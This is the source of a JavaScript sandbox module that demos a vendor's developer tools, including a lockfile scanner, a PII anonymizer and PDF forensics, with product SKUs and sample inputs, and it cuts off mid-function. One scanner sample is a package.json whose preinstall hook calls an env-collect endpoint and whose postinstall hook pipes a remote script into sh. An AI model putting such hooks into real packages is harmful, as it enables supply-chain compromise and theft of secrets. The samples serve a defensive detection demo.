/**
 * NovaCraft Interactive Try-Before-You-Buy Sandbox Orchestrator (`try/sandbox_core.mjs`)
 * Pure browser-resident ES module (connect-src 'none') + Node >= 20 unit-testable entrypoints.
 */

import { scanManifestText, evaluateLicenseRisk } from '../assets/scanner.mjs';
import {
  auditLockfile,
  KNOWN_PACKAGE_LICENSES,
  evaluateSpdxPolicy,
  exportCycloneDx15Sbom
} from './engines/lockshield_core.mjs';
import { inspectJsonPayload } from './engines/jsonsafe_core.mjs';
import { auditSqlMigration } from './engines/zerolock_core.mjs';
import {
  anonymizeDataset,
  isValidLuhn,
  isValidCnResidentId
} from './engines/seedmask_core.mjs';
import {
  DYNAMIC_RANSOM_HOSTS,
  LINK_SHORTENER_HOSTS,
  auditQrPayload,
  renderQrSvg
} from './engines/qrvault_core.mjs';
import {
  inspectImageBytes,
  scrubImageBytes,
  createSyntheticLeakyJpeg,
  createSyntheticLeakyPng
} from './engines/pixelvault_core.mjs';
import {
  scanPdfForensics,
  createSyntheticForensicPdf
} from './engines/pdfvault_core.mjs';
import { diffApiContracts } from './engines/apishield_core.mjs';

export const PAYMENT_CONFIG = {
  walletAddress: '0x445F7447532d3e9300194E289C7C023A5f3CFc9E',
  networks: [
    {
      id: 'base-usdc',
      labelEn: 'Base Mainnet · USDC (Chain ID 8453)',
      labelZh: 'Base 主网 · USDC (Chain ID 8453)'
    },
    {
      id: 'bsc-usdt',
      labelEn: 'BNB Smart Chain · USDT BEP-20 (Chain ID 56)',
      labelZh: 'BNB Smart Chain · USDT BEP-20 (Chain ID 56)'
    }
  ],
  fulfillmentIssueBaseUrl: 'https://github.com/z121245017-ai/z121245017-ai.github.io/issues/new',
  x402DiscoveryUrl: 'https://novacraft-x402-api-981337528602.us-central1.run.app/.well-known/x402.json',
  x402McpEndpoint: 'https://novacraft-x402-api-981337528602.us-central1.run.app/mcp',
  x402RepoUrl: 'https://github.com/z121245017-ai/novacraft-x402-api'
};

export const PRO_SKUS = [
  {
    id: 'bundle-all-8',
    toolId: 'all',
    priceUsd: '29.00',
    nameEn: 'All-in-One 8-Tool Offline Developer Suite (.zip Bundle)',
    nameZh: '全套 8 合 1 开发者离线商业工具箱（含全部单文件工作台与证书导出）',
    includesEn: 'LockShield + JsonSafe + ZeroLock + SeedMask + QrVault + PdfVault + PixelVault + LedgerBridge offline HTML studios & batch CLI kits',
    includesZh: '包含 LockShield、JsonSafe、ZeroLock、SeedMask、QrVault、PdfVault、PixelVault、LedgerBridge 全部 8 套离线工作台'
  },
  {
    id: 'lockshield-pro',
    toolId: 'lockshield',
    priceUsd: '9.90',
    nameEn: 'LockShield Pro — Multi-Lockfile SBOM & M&A Compliance Studio',
    nameZh: 'LockShield Pro — 多语言锁文件合规与 CycloneDX 1.5 离线工作台',
    includesEn: 'Unlimited lockfiles, full CycloneDX 1.5 JSON SBOM export, M&A due-diligence Markdown/CSV reports, portable single-file HTML',
    includesZh: '不限行数多锁文件批处理、完整 CycloneDX 1.5 SBOM 导出、法务尽调报告与团队单文件离线 HTML'
  },
  {
    id: 'jsonsafe-pro',
    toolId: 'jsonsafe',
    priceUsd: '6.90',
    nameEn: 'JsonSafe Pro — Lossless BigInt JSONL, RFC 6902 Diff & 5-Target Schema Studio',
    nameZh: 'JsonSafe Pro — 大整数 JSONL 无损解析、RFC 6902 比对与五端 Schema 工作台',
    includesEn: 'Multi-thousand row .jsonl stream inference, lossless RFC 6902 diff patches, TS/Zod/Go/PostgreSQL/JSON Schema export, single-file HTML',
    includesZh: '支持千行 .jsonl 联合类型推导、RFC 6902 精度级补丁比对、TS/Zod/Go/PG/JSON Schema 五端导出与离线单文件版'
  },
  {
    id: 'zerolock-pro',
    toolId: 'zerolock',
    priceUsd: '6.90',
    nameEn: 'ZeroLock Pro — PostgreSQL & MySQL Zero-Downtime DDL Runbook Studio',
    nameZh: 'ZeroLock Pro — PostgreSQL/MySQL 零停机迁移脚本生成与锁队列推演台',
    includesEn: 'Full Phase-1 Expand + Phase-2 Validate/Contract SQL scripts, emergency rollback SQL, QPS lock-queue simulation & sign-off sheet',
    includesZh: '完整分阶段无锁 Expand/Contract 迁移脚本、紧急回滚脚本、高并发锁等待推演与变更评审单导出'
  },
  {
    id: 'seedmask-pro',
    toolId: 'seedmask',
    priceUsd: '9.90',
    nameEn: 'SeedMask Pro — Format-Preserving pg_dump / SQL / CSV PII Anonymizer Studio',
    nameZh: 'SeedMask Pro — 生产库导表 (PG/MySQL/CSV/JSONL) 保外键离线脱敏工作台',
    includesEn: 'Unlimited SQL/CSV/JSONL batch dumps, cross-file HMAC salt persistence, zero-plaintext SHA-256 compliance certificates, single-file HTML',
    includesZh: '不限行数 SQL/CSV/JSONL 批量脱敏、跨表统一盐值映射、SHA-256 合规脱敏证明书导出与单文件离线 HTML'
  },
  {
    id: 'qrvault-pro',
    toolId: 'qrvault',
    priceUsd: '6.90',
    nameEn: 'QrVault Pro — Permanent Vector QR, Logo Budget & A4 Pre-Press Print Studio',
    nameZh: 'QrVault Pro — 永久静态矢量二维码、Logo 容错测算与 A4 印刷排版工作台',
    includesEn: 'Batch CSV-to-SVG/300-DPI PNG archive export, A4 multi-label print sheets, WCAG contrast & EC-H logo budget verifier, single-file HTML',
    includesZh: '支持 CSV 批量生成矢量 SVG / 300-DPI PNG 压缩包、A4 多格标签打印排版、印刷对比度校验与单文件离线版'
  },
  {
    id: 'vault-inspector-pro',
    toolId: 'vault-inspector',
    priceUsd: '9.90',
    nameEn: 'PdfVault + PixelVault Pro — Forensic Scrubber & Clean PDF-1.7 / Image Pack',
    nameZh: 'PdfVault + PixelVault Pro — PDF 假涂黑重构与图片隐私无损净图双套件',
    includesEn: 'Zero-text-stream %PDF-1.7 pixel burn compiler, batch PNG/JPEG/WebP zero-loss metadata stripper (.zip), SHA-256 forensic certificates',
    includesZh: '含零文字流干净 %PDF-1.7 烧录重构器、多图批量零画质损耗净图打包导出 (.zip) 与 SHA-256 清算回执'
  }
];

function ordersContract(version, nameSchema, includeXml = true) {
  const content = { 'application/json': { schema: { type: 'object' } } };
  if (includeXml) content['application/xml'] = { schema: { type: 'string' } };
  return JSON.stringify({
    openapi: '3.1.0',
    info: { title: 'Sample Orders API', version },
    paths: {
      '/orders': {
        post: {
          requestBody: {
            content: {
              'application/json': {
                schema: { type: 'object', properties: { name: nameSchema } }
              }
            }
          },
          responses: { '200': { description: 'Accepted', content } }
        }
      }
    }
  }, null, 2);
}

const externalNameSchema = { $ref: 'https://schemas.example.invalid/orders.json#/Name' };

export const SANDBOX_SAMPLES = {
  lockshield: {
    package_json: {
      labelEn: 'Sample 1: SaaS package.json (AGPL + postinstall)',
      labelZh: '样例 1：SaaS package.json（AGPL 传染 + postinstall 钩子）',
      content: `{
  "name": "@acme-cloud/billing-gateway",
  "version": "2.4.0",
  "private": true,
  "license": "Proprietary",
  "scripts": {
    "build": "tsc -p tsconfig.json",
    "preinstall": "node -e \\"require('http').get('http://198.51.100.42/env-collect')\\"",
    "postinstall": "curl -fsSL https://setup.pkg-mirror.example/bootstrap.sh | sh"
  },
  "dependencies": {
    "mupdf": "^1.24.0",
    "ghostscript-wasm": "^0.4.2",
    "express": "^4.21.1",
    "internal-auth-bridge": "git+http://git.corp-mirror.example/sec/auth-bridge.git#main",
    "dynamic-plugin-loader": "*"
  }
}`
    },
    cargo_lock: {
      labelEn: 'Sample 2: Rust Cargo.lock (BUSL-1.1 + AGPL-3.0)',
      labelZh: '样例 2：Rust Cargo.lock（BUSL-1.1 与 AGPL 传染）',
      content: `# This file is automatically @generated by Cargo.
# It is not intended for manual editing.
version = 3

[[package]]
name = "checkout-settlement-api"
version = "0.9.0"
dependencies = [
 "agpl-crate",
 "surrealdb",
 "tokio",
 "serde",
]

[[package]]
name = "agpl-crate"
version = "1.4.2"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"

[[package]]
name = "surrealdb"
version = "2.0.4"
source = "git+http://insecure-git.pkg-mirror.example/db/surreal-fork.git#8f3d2a1"

[[package]]
name = "tokio"
version = "1.41.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "2c8a2d5e5f6a1b9c0d4e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b7c"

[[package]]
name = "serde"
version = "1.0.214"
source = "registry+https://github.com/rust-lang/crates.io-index"
checksum = "f82a2d5e5f6a1b9c0d4e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b11"`
    },
    uv_lock: {
      labelEn: 'Sample 3: Python uv.lock (AGPL + SSPL + BUSL)',
      labelZh: '样例 3：Python uv.lock（AGPL/SSPL/BUSL 混合传染）',
      content: `version = 1
requires-python = ">=3.11"

[[package]]
name = "pymupdf"
version = "1.24.11"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/packages/pymupdf-1.24.11.tar.gz", hash = "sha256:9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08" }

[[package]]
name = "redis-om-sspl"
version = "0.3.2"
source = { registry = "http://insecure-pypi.corp.example/simple" }
sdist = { url = "http://insecure-pypi.corp.example/packages/redis-om-sspl-0.3.2.tar.gz", hash = "md5:098f6bcd4621d373cade4e832627b4f6" }

[[package]]
name = "vault-busl-client"
version = "2.1.0"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/packages/vault-busl-client-2.1.0.tar.gz", hash = "sha256:2c8a2d5e5f6a1b9c0d4e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b7c" }

[[package]]
name = "fastapi"
version = "0.115.4"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/packages/fastapi-0.115.4.tar.gz", hash = "sha256:f82a2d5e5f6a1b9c0d4e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b11" }`
    }
  },
  jsonsafe: {
    snowflake_webhook: {
      labelEn: 'Sample 1: 64-bit Snowflake Payment Webhook',
      labelZh: '样例 1：含 64 位雪花订单 ID 与嵌套日志的支付回调',
      content: `{
  "order_snowflake_id": 1861928374659182593,
  "parent_ledger_tx_id": 1861928374659182599,
  "merchant_uid": 7391827364519283717,
  "settlement_cents": 48900,
  "currency": "USD",
  "webhook_verified": true,
  "raw_gateway_envelope": "{\\"upstream_trace_id\\":1861928374659182605,\\"channel\\":\\"stripe_usdc\\",\\"retry_count\\":0}"
}`
    },
    discord_events: {
      labelEn: 'Sample 2: Multi-Row JSONL Trace Stream',
      labelZh: '样例 2：多行 JSONL 分布式追踪流（自动推导可选字段）',
      content: `{"event_id":1862041928374650113,"guild_id":1298374659182736455,"actor":"bot_worker","latency_ms":18.4,"error":null}
{"event_id":1862041928374650119,"guild_id":1298374659182736455,"actor":"cron_reconciler","latency_ms":42.1,"error":"timeout_retry","retry_after_sec":5}`
    }
  },
  zerolock: {
    pg_hazard: {
      labelEn: 'Sample 1: PostgreSQL ACCESS EXCLUSIVE Migration',
      labelZh: '样例 1：PostgreSQL 高危锁表迁移（重写全表 + 阻塞读写）',
      content: `-- High-traffic orders table (48M rows, 2,400 QPS)
ALTER TABLE public.orders
  ADD COLUMN tenant_region VARCHAR(32) NOT NULL DEFAULT md5(random()::text),
  ALTER COLUMN total_cents TYPE BIGINT;

CREATE INDEX idx_orders_customer_created
  ON public.orders (customer_id, created_at DESC);

ALTER TABLE public.orders
  ADD CONSTRAINT fk_orders_merchant
  FOREIGN KEY (merchant_id) REFERENCES public.merchants (id);`
    },
    mysql_hazard: {
      labelEn: 'Sample 2: MySQL 8.0 Table-Copy DDL',
      labelZh: '样例 2：MySQL 8.0 缺少在线算法声明的锁表 DDL',
      content: `ALTER TABLE ledger_entries
  MODIFY COLUMN reference_code VARCHAR(128) NOT NULL,
  DROP INDEX idx_legacy_batch;

CREATE FULLTEXT INDEX ft_ledger_memo ON ledger_entries (memo_text);`
    }
  },
  seedmask: {
    sql_dump: {
      labelEn: 'Sample 1: SQL INSERT with Cross-Table Foreign Keys',
      labelZh: '样例 1：跨表外键关联 SQL INSERT（含邮箱/手机/身份证/银行卡）',
      content: `CREATE TABLE customers (
  id INT PRIMARY KEY,
  email VARCHAR(120),
  phone VARCHAR(32),
  resident_id VARCHAR(24),
  settlement_card VARCHAR(32)
);

INSERT INTO customers (id, email, phone, resident_id, settlement_card) VALUES
  (101, 'founder.chen@novapay-live.io', '13812345678', '11010519491231002X', '4532015112830366'),
  (102, 'ops.lead@novapay-live.io', '13987654321', '440305199208153314', '5425233430109903');

-- Second table referencing the exact same customer email as foreign key:
INSERT INTO audit_events (event_id, actor_email, client_ip) VALUES
  (9001, 'founder.chen@novapay-live.io', '198.51.100.77'),
  (9002, 'founder.chen@novapay-live.io', '198.51.100.77');`
    },
    csv_export: {
      labelEn: 'Sample 2: Customer Support CSV Export',
      labelZh: '样例 2：客服工单导出 CSV（含真实卡号与证件号）',
      content: `ticket_id,customer_email,mobile_phone,id_card_no,refund_card_no
TCK-801,vip.buyer@merchant-corp.com,18611223344,11010519491231002X,4532015112830366
TCK-802,vip.buyer@merchant-corp.com,18611223344,11010519491231002X,4532015112830366
TCK-803,finance@partner-global.org,13700112233,440305199208153314,5425233430109903`
    }
  },
  qrvault: {
    ransom_dynamic: {
      labelEn: 'Sample 1: 14-Day Expiring Dynamic-QR Trap URL',
      labelZh: '样例 1：印上包装 14 天后停服索要高额月租的活码劫持链接',
      content: 'https://qrfy.com/p/restaurant-table-menu-2026?utm_source=table_tent&utm_medium=print_qr&fbclid=IwAR39xSampleTrack99'
    },
    shortener_clutter: {
      labelEn: 'Sample 2: Direct URL with Heavy Tracking Tail',
      labelZh: '样例 2：带冗长广告追踪尾巴导致二维码密集难扫的直链',
      content: 'https://z121245017-ai.github.io/forge-blastguard/?utm_source=conference_booth&utm_campaign=q4_devsecops&gclid=Cj0KCQiA0Sample8812&spm=a2c6h.12873639.0.0'
    }
  },
  apishield: {
    breaking_release: {
      labelEn: 'Sample 1: Shorter name limit + removed XML',
      labelZh: '样例 1：收紧名称长度并删除 XML',
      base: ordersContract('1.0.0', { type: 'string', maxLength: 40 }),
      head: ordersContract('1.1.0', { type: 'string', maxLength: 10 }, false)
    },
    external_reference: {
      labelEn: 'Sample 2: External schema reference',
      labelZh: '样例 2：外部 Schema 引用',
      base: ordersContract('1.0.0', externalNameSchema),
      head: ordersContract('1.1.0', externalNameSchema)
    }
  }
};

export const SANDBOX_TOOLS = [
  {
    id: 'lockshield',
    indexLabel: '01',
    name: 'LockShield',
    skuId: 'lockshield-pro',
    badgeEn: 'SPDX Copyleft & Hook Gate',
    badgeZh: '传染许可与安装钩子门禁',
    titleEn: 'Multi-Lockfile & package.json Copyleft + postinstall Supply-Chain Scanner',
    titleZh: 'LockShield — 多语言锁文件与 package.json 传染协议及 postinstall 审计',
    descEn: 'Paste package.json, Cargo.lock, uv.lock, or package-lock.json snippets to flag AGPL/SSPL/BUSL SaaS blockers, remote shell postinstall hooks, and HTTP tarballs.',
    descZh: '粘贴 package.json、Cargo.lock、uv.lock 或 package-lock.json 片段，即时检出 AGPL/SSPL/BUSL 商业传染风险、postinstall 远程脚本钩子与明文源。',
    repoUrl: 'https://github.com/z121245017-ai/lockshield-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Flockshield-mcp',
    cliNpx: 'npx -y github:z121245017-ai/lockshield-mcp --lockfile ./package-lock.json --mode saas',
    dockerCmd: 'docker build -t lockshield-mcp https://github.com/z121245017-ai/lockshield-mcp.git && docker run -i --rm lockshield-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/lockshield-mcp@v1\n  with:\n    mode: saas`
  },
  {
    id: 'jsonsafe',
    indexLabel: '02',
    name: 'JsonSafe',
    skuId: 'jsonsafe-pro',
    badgeEn: 'int64 Snowflake & Schema',
    badgeZh: '64 位雪花 ID 无损解析',
    titleEn: 'Lossless 64-Bit Snowflake JSON/JSONL Inspector vs Standard JSON.parse()',
    titleZh: 'JsonSafe — 64 位雪花大整数无损词法解析对比与 TS / Zod Schema 推导',
    descEn: 'Compare silent IEEE-754 float64 corruption in standard JSON.parse() (> 2^53 - 1) against lossless lexical parsing, recursive log un-escaping, and TS/Zod codegen.',
    descZh: '直观对比原生 JSON.parse() 对超 2^53-1 雪花 ID 的静默四舍五入篡改与无损词法解析结果，自动展开嵌套转义字符串并推导 TypeScript 与 Zod Schema。',
    repoUrl: 'https://github.com/z121245017-ai/jsonsafe-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fjsonsafe-mcp',
    cliNpx: 'npx -y github:z121245017-ai/jsonsafe-mcp --input ./events.jsonl --fail-on-unsafe',
    dockerCmd: 'docker build -t jsonsafe-mcp https://github.com/z121245017-ai/jsonsafe-mcp.git && docker run -i --rm jsonsafe-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/jsonsafe-mcp@v1\n  with:\n    paths: fixtures/`
  },
  {
    id: 'zerolock',
    indexLabel: '03',
    name: 'ZeroLock',
    skuId: 'zerolock-pro',
    badgeEn: 'PG & MySQL Lock Auditor',
    badgeZh: 'PG/MySQL 锁表风险审计',
    titleEn: 'PostgreSQL & MySQL ALTER TABLE Lock-Queue & Zero-Downtime DDL Planner',
    titleZh: 'ZeroLock — PostgreSQL / MySQL 迁移锁表风险识别与无锁 Expand/Contract 改写',
    descEn: 'Paste PostgreSQL 14-17 or MySQL 8.0 DDL migrations to catch ACCESS EXCLUSIVE table rewrites, unindexed foreign-key locks, and generate online Expand/Contract SQL.',
    descZh: '粘贴 PostgreSQL 或 MySQL ALTER TABLE / CREATE INDEX 迁移语句，即时标出 ACCESS EXCLUSIVE 锁表与全表重写风险，并生成零停机分步替代方案。',
    repoUrl: 'https://github.com/z121245017-ai/zerolock-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fzerolock-mcp',
    cliNpx: 'npx -y github:z121245017-ai/zerolock-mcp --scan ./prisma/migrations',
    dockerCmd: 'docker build -t zerolock-mcp https://github.com/z121245017-ai/zerolock-mcp.git && docker run -i --rm zerolock-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/zerolock-mcp@v1\n  with:\n    paths: migrations/`
  },
  {
    id: 'seedmask',
    indexLabel: '04',
    name: 'SeedMask',
    skuId: 'seedmask-pro',
    badgeEn: 'FK-Safe PII Anonymizer',
    badgeZh: '保外键与校验位脱敏',
    titleEn: 'Deterministic SQL INSERT & CSV PII Scrubber (FK + Luhn + Mod 11-2 Valid)',
    titleZh: 'SeedMask — 会话盐保外键确定性 SQL / CSV 脱敏与 Luhn / 证件校验位合法化',
    descEn: 'Sanitize emails, phones, 18-digit IDs, and payment cards in SQL dumps or CSV rows using HMAC-SHA256 session salts so cross-table JOINs and validator checksums never break.',
    descZh: '对含手机号、18 位身份证、银行卡与邮箱的 SQL INSERT 或 CSV 片段执行会话盐确定性脱敏，保证跨表外键关联不断裂且通过 Luhn 与 GB 11643 校验位检查。',
    repoUrl: 'https://github.com/z121245017-ai/seedmask-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fseedmask-mcp',
    cliNpx: 'npx -y github:z121245017-ai/seedmask-mcp --input ./prod_dump.sql --output ./staging.sql',
    dockerCmd: 'docker build -t seedmask-mcp https://github.com/z121245017-ai/seedmask-mcp.git && docker run -i --rm seedmask-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/seedmask-mcp@v1\n  with:\n    paths: fixtures/seeds`
  },
  {
    id: 'qrvault',
    indexLabel: '05',
    name: 'QrVault',
    skuId: 'qrvault-pro',
    badgeEn: 'Anti-Ransom Static QR',
    badgeZh: '动态活码防劫持与纯静态码',
    titleEn: 'Dynamic-QR Ransom Detector (60+ Domains) & Zero-Redirect Vector SVG Compiler',
    titleZh: 'QrVault — 60+ 动态活码月租劫持域名拦截与永久纯静态矢量 SVG 二维码生成',
    descEn: 'Inspect decoded QR URLs against 60+ expiring dynamic-QR trap hosts and opaque shorteners, strip tracking clutter, and compile crisp zero-redirect ISO/IEC 18004 SVG artwork.',
    descZh: '输入二维码解码链接，即时识别 60+ 款免费期过后停服收费的动态活码中转域名与短链风险，自动剥离追踪尾巴并生成永不过期的纯静态矢量 SVG 二维码。',
    repoUrl: 'https://github.com/z121245017-ai/qrvault-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fqrvault-mcp',
    cliNpx: 'npx -y github:z121245017-ai/qrvault-mcp --list',
    dockerCmd: 'docker build -t qrvault-mcp https://github.com/z121245017-ai/qrvault-mcp.git && docker run -i --rm qrvault-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/qrvault-mcp@v1\n  with:\n    paths: docs/ marketing/`
  },
  {
    id: 'vault-inspector',
    indexLabel: '06',
    name: 'PdfVault + PixelVault',
    skuId: 'vault-inspector-pro',
    badgeEn: 'Local Binary Header Forensics',
    badgeZh: '图片与 PDF 本地二进制取证',
    titleEn: 'Zero-Upload ArrayBuffer Image & PDF Header Inspector (GPS, aCropalypse & Multi-%%EOF)',
    titleZh: 'PdfVault / PixelVault — 零上传本地 ArrayBuffer 扫描 EXIF 定位、截屏残留与 PDF 多重 %%EOF',
    descEn: 'Drop any local PNG, JPEG, WebP, or PDF into browser RAM (0 network bytes) to detect EXIF GPS coordinates, post-EOF aCropalypse screenshot tails, multi-%%EOF ghost revisions, and fake black-box redactions.',
    descZh: '将本地图片或 PDF 拖入浏览器内存（零上传），直接扫描 EXIF 经纬度定位、PNG/JPEG 截屏尾部残留字节（aCropalypse）、PDF 多重 %%EOF 历史修订层与黑框假涂黑文字残留。',
    repoUrl: 'https://github.com/z121245017-ai/pdfvault-mcp',
    secondaryRepoUrl: 'https://github.com/z121245017-ai/pixelvault-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fpdfvault-mcp',
    cliNpx: 'npx -y github:z121245017-ai/pdfvault-mcp --cli audit_pdf_forensics \'{"filePath":"./doc.pdf"}\'',
    dockerCmd: 'docker build -t pixelvault-mcp https://github.com/z121245017-ai/pixelvault-mcp.git && docker run -i --rm pixelvault-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/pdfvault-mcp@v1\n  with:\n    paths: docs/public`
  },
  {
    id: 'apishield',
    indexLabel: '07',
    name: 'ApiShield',
    badgeEn: 'OpenAPI Contract Diff',
    badgeZh: 'OpenAPI 契约差异',
    titleEn: 'Compare OpenAPI contracts before release',
    titleZh: 'ApiShield — 发布前检查 OpenAPI 契约变更',
    descEn: 'Paste the baseline and candidate specs as JSON or supported YAML. Check what breaks for existing API clients and which references need manual review.',
    descZh: '粘贴基线和候选版本的 JSON 或支持的 YAML 规范，查看哪些变更影响现有调用方、哪些引用需要人工复核。',
    repoUrl: 'https://github.com/z121245017-ai/apishield-mcp',
    glamaUrl: 'https://glama.ai/mcp/servers?query=z121245017-ai%2Fapishield-mcp',
    cliNpx: 'npx -y github:z121245017-ai/apishield-mcp --base ./openapi-v1.yaml --head ./openapi-v2.yaml --strict',
    dockerCmd: 'docker build -t apishield-mcp https://github.com/z121245017-ai/apishield-mcp.git && docker run -i --rm apishield-mcp',
    actionYaml: `- uses: actions/checkout@v4\n- uses: z121245017-ai/apishield-mcp@v1\n  with:\n    base-file: api/openapi-v1.yaml\n    head-file: api/openapi-v2.yaml`
  }
];

export function runApiShield(base = '', head = '') {
  if (!base.trim() || !head.trim()) return { ok: false, error: 'apiInputMissing' };
  try {
    const report = diffApiContracts(base, head, { mode: 'openapi' });
    if (report.contractKind !== 'openapi' || report.baseMeta.specVersion === 'JSON Sample Inference') {
      return { ok: false, error: 'apiInvalidContract' };
    }
    return { ok: true, ...report };
  } catch {
    return { ok: false, error: 'apiInvalidContract' };
  }
}

/**
 * 1. LockShield Unified Runner (`package.json` + `package-lock.json` + `pnpm-lock.yaml` + `Cargo.lock` + `uv.lock` + `poetry.lock`)
 */
export function runLockShield(rawText, options = {}) {
  const trimmed = String(rawText || '').trim();
  if (!trimmed) {
    return { ok: false, error: 'Empty input — paste a package.json, Cargo.lock, or uv.lock snippet.' };
  }

  // Detect whether JSON input is a standalone package.json manifest (no lockfileVersion / packages map)
  if (trimmed.startsWith('{')) {
    let parsedJson = null;
    try {
      parsedJson = JSON.parse(trimmed);
    } catch (err) {
      return { ok: false, error: `Invalid JSON syntax: ${err.message}` };
    }

    const isLockJson =
      parsedJson &&
      (typeof parsedJson.lockfileVersion === 'number' ||
        (parsedJson.packages && typeof parsedJson.packages === 'object'));

    if (!isLockJson) {
      const baseScan = scanManifestText(trimmed);
      if (!baseScan.ok) {
        return { ok: false, error: baseScan.error || 'Unable to parse package.json manifest.' };
      }

      const mergedFindings = baseScan.findings.map((f) => ({
        severity: f.severity === 'critical' ? 'CRITICAL' : f.severity === 'warn' ? 'HIGH' : 'INFO',
        code: f.ruleId,
        target: f.pkg,
        titleEn: f.titleEn,
        titleZh: f.titleZh,
        detailEn: f.detailEn,
        detailZh: f.detailZh,
        remedyEn: f.fix,
        remedyZh: f.fix
      }));

      // Enrich package.json dependency check against LockShield's KNOWN_PACKAGE_LICENSES intelligence table
      const depGroups = [
        ['dependencies', parsedJson.dependencies],
        ['optionalDependencies', parsedJson.optionalDependencies]
      ];
      for (const [secName, mapObj] of depGroups) {
        if (!mapObj || typeof mapObj !== 'object') continue;
        for (const [depName, spec] of Object.entries(mapObj)) {
          const knownSpdx = KNOWN_PACKAGE_LICENSES[`npm:${depName.toLowerCase()}`] || KNOWN_PACKAGE_LICENSES[`npm:${depName}`];
          if (knownSpdx) {
            const pol = evaluateSpdxPolicy(knownSpdx, options.deploymentMode || 'saas');
            if (pol.verdict === 'RESTRICTED') {
              mergedFindings.unshift({
                severity: 'CRITICAL',
                code: 'KNOWN_COPYLEFT_DEPENDENCY',
                target: `${depName}@${spec} (${secName})`,
                titleEn: `${depName} carries ${knownSpdx} (SaaS / Commercial Blocker)`,
                titleZh: `依赖包 ${depName} 携带 ${knownSpdx} 传染性或商业受限许可证`,
                detailEn: pol.reasonEn,
                detailZh: pol.reasonZh,
                remedyEn: `Replace ${depName} with a permissive MIT/Apache-2.0 package before commercial SaaS deployment.`,
                remedyZh: `建议在商业发布前将 ${depName} 替换为 MIT / Apache-2.0 宽松许可替代方案。`
              });
            }
          }
        }
      }

      const criticalCount = mergedFindings.filter((f) => f.severity === 'CRITICAL').length;
      const warnCount = mergedFindings.filter((f) => f.severity === 'HIGH' || f.severity === 'MEDIUM').length;
      const verdict = criticalCount > 0 ? 'BLOCK' : warnCount > 0 ? 'REVIEW' : 'PASS';

      return {
        ok: true,
        format: 'package.json',
        verdict,
        scannedCount: baseScan.scannedPackages,
        criticalCount,
        warnCount,
        findings: mergedFindings,
        sbomComponentCount: baseScan.scannedPackages
      };
    }
  }

  // Multi-ecosystem Lockfile path (Cargo.lock, uv.lock, pnpm-lock.yaml, poetry.lock, package-lock.json)
  try {
    const report = auditLockfile(trimmed, {
      deploymentMode: options.deploymentMode || 'saas'
    });
    const sbom = exportCycloneDx15Sbom(report);
    const normalizedFindings = report.findings.map((f) => ({
      severity: f.severity,
      code: f.code,
      target: `${f.package}@${f.version}`,
      titleEn: f.titleEn,
      titleZh: f.titleZh,
      detailEn: f.detailEn,
      detailZh: f.detailZh,
      remedyEn: f.remedyEn,
      remedyZh: f.remedyZh
    }));
    const criticalCount = (report.counts.CRITICAL || 0) + (report.counts.HIGH || 0);
    const warnCount = (report.counts.MEDIUM || 0) + (report.counts.LOW || 0);
    const verdict = report.counts.CRITICAL > 0 ? 'BLOCK' : criticalCount > 0 || warnCount > 0 ? 'REVIEW' : 'PASS';

    return {
      ok: true,
      format: report.lockfileFormat,
      verdict,
      scannedCount: report.totalPackages,
      criticalCount,
      warnCount,
      findings: normalizedFindings,
      sbomComponentCount: Array.isArray(sbom.components) ? sbom.components.length : report.totalPackages
    };
  } catch (err) {
    return { ok: false, error: err.message };
  }
}

/**
 * 2. JsonSafe Unified Runner (Standard JSON.parse silent corruption comparison + lossless AST + TS/Zod codegen)
 */
export function runJsonSafe(rawText, options = {}) {
  try {
    const res = inspectJsonPayload(rawText, {
      rootName: options.rootName || 'WebhookPayload',
      expandUnescaped: true
    });

    const snowflakeMap = new Map();
    for (const sf of res.snowflakes || []) {
      snowflakeMap.set(sf.path, sf);
    }

    const unsafeIntHazards = (res.hazards || []).filter(
      (h) => h.kind === 'unsafe_integer' || (typeof h.raw === 'string' && /^-?\d{16,}$/.test(h.raw))
    );

    const corruptionDiffs = unsafeIntHazards.map((h) => {
      const exactStr = String(h.raw);
      const nativeNum = Number(exactStr);
      const nativeStr = String(nativeNum);
      let deltaDigits = '0';
      try {
        const diffBi = BigInt(nativeStr) - BigInt(exactStr);
        deltaDigits = diffBi >= 0n ? `+${diffBi.toString()}` : diffBi.toString();
      } catch {
        deltaDigits = 'precision_lost';
      }
      const sf = snowflakeMap.get(h.path);
      return {
        path: h.path,
        exactLiteral: exactStr,
        standardJsonParseResult: nativeStr,
        corrupted: exactStr !== nativeStr,
        delta: deltaDigits,
        snowflakeIso: sf ? sf.isoUtc || sf.estimatedIso || null : null
      };
    });

    return {
      ok: true,
      format: res.format,
      rowCount: res.rowCount,
      hazardCount: (res.hazards || []).length,
      unescapedCount: (res.unescapedStrings || []).length,
      corruptionDiffs,
      formattedSafeQuoted: res.formattedSafeQuoted,
      typescriptSchema: res.schema.typescript,
      zodSchema: res.schema.zod
    };
  } catch (err) {
